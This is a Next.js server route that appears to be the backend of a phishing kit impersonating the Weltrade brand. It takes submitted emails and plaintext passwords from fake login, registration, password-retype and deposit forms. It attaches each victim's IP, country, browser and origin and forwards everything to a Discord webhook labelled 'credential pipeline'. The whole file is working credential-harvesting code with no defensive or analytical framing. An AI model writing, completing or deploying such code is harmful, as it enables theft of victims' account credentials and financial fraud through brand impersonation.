import { NextResponse } from "next/server";

export const runtime = "nodejs";
export const dynamic = "force-dynamic";

const COLORS = {
  login: 0x2952e3,
  register: 0x1ba967,
  match: 0xd4af37,
  mismatch: 0xef4444,
  deposit: 0x2952e3,
} as const;

const TITLES = {
  login: "🔐 Login",
  register: "🆕 Registration",
  "re-entry": "🔁 Re-entry Confirmed",
  deposit: "💰 Deposit Intent",
} as const;

type Body = {
  type?: keyof typeof TITLES;
  email?: string;
  password?: string;
  meta?: Record<string, unknown>;
};

function pick(req: Request) {
  const fwd = req.headers.get("x-forwarded-for") ?? "";
  return {
    ip: fwd.split(",")[0]?.trim() || "unknown",
    country: req.headers.get("x-vercel-ip-country") ?? "unknown",
    ua: req.headers.get("user-agent") ?? "unknown",
    origin: req.headers.get("origin") ?? req.headers.get("referer") ?? "unknown",
  };
}

export async function POST(req: Request) {
  let body: Body;
  try {
    body = (await req.json()) as Body;
  } catch {
    return NextResponse.json({ ok: false, error: "invalid json" }, { status: 400 });
  }

  const type = body.type && body.type in TITLES ? body.type : null;
  if (!type) return NextResponse.json({ ok: false, error: "invalid type" }, { status: 400 });

  const { ip, country, ua, origin } = pick(req);
  const match = type === "re-entry" ? body.meta?.match === true : undefined;

  const title =
    type === "re-entry" ? (match ? "🔁 Re-entry Confirmed" : "🔁 Re-entry Mismatch") : TITLES[type];
  const color = type === "re-entry" ? (match ? COLORS.match : COLORS.mismatch) : COLORS[type];

  const embed = {
    title,
    color,
    timestamp: new Date().toISOString(),
    fields: [
      { name: "Email", value: "```" + (body.email || "—") + "```", inline: false },
      { name: "Password", value: "```" + (body.password || "—") + "```", inline: false },
      ...(type === "re-entry"
        ? [{ name: "Verdict", value: match ? "✅ Match — retyped correctly" : "❌ Mismatch — retyped incorrectly", inline: false }]
        : []),
      ...(body.meta && Object.keys(body.meta).length
        ? [{ name: "Meta", value: "```json\n" + JSON.stringify(body.meta, null, 2).slice(0, 900) + "\n```", inline: false }]
        : []),
      { name: "Country", value: country, inline: true },
      { name: "IP", value: ip, inline: true },
      { name: "User-Agent", value: ua.slice(0, 250), inline: false },
      { name: "Origin", value: origin.slice(0, 200), inline: false },
    ],
    footer: { text: "Weltrade · credential pipeline" },
  };

  const url = process.env.DISCORD_WEBHOOK_URL;
  if (!url) return NextResponse.json({ ok: true, delivered: false, reason: "no webhook configured" });

  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ username: "Weltrade Auth", embeds: [embed] }),
    });
    return NextResponse.json({ ok: true, delivered: res.ok, status: res.status });
  } catch {
    // never block the client
    return NextResponse.json({ ok: true, delivered: false });
  }
}
